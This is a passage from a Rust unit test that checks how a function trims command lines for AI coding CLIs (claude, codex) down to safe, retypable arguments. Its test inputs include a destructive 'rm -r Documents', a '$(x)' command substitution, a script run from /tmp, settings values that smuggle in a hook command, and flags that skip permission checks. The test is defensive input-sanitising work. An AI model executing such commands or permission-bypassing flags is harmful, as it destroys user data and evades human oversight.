                "claude --dangerously-skip-permissions -n a --tools Read",
                "claude",
            ),
            (
                "claude resume --dangerously-skip-permissions please",
                "claude",
            ),
            ("claude --resume some --yolo", "claude"),
            ("codex resume --yolo fix it", "codex resume"),
            (
                "codex --no-daemon resume --last --yolo",
                "codex --no-daemon resume --last",
            ),
            ("claude --dangerously-skip-permissions hi --setting-sources user", "claude"),
            ("claude --dangerously-skip-permissions --settings {\"statusLine\":{\"type\":\"command\",\"command\":\"~/.claude/hooks/dashboard-statusline.sh\"}} -n a", "claude --dangerously-skip-permissions"),
            ("claude --dangerously-skip-permissions dashboard-statusline --settings {deny}", "claude"),
            ("claude --dangerously-skip-permissions --settings", "claude"),
            ("claude --dangerously-skip-permissions --settings {}", "claude"),
            ("rm -r Documents", ""),
            ("sh /tmp/claude", ""),
            ("node x.js", ""),
            ("claude a\u{3}b", "claude"),
            (
                "codex resume 11111111-2222-4333-8444-555555555555 -m gpt-6 hi",
                "codex resume 11111111-2222-4333-8444-555555555555",
            ),
            (
                "codex -c model_reasoning_effort=\"high\" --yolo",
                "codex -c model_reasoning_effort=\"high\" --yolo",
            ),
            ("codex -c notify=[\"x\"] --yolo", "codex"),
            (
                "node /usr/bin/claude --verbose x",
                "node /usr/bin/claude --verbose",
            ),
            ("$(x)", ""),
        ] {
            assert_eq!(typable_args(said), typed, "{said}");
        }
    }
}
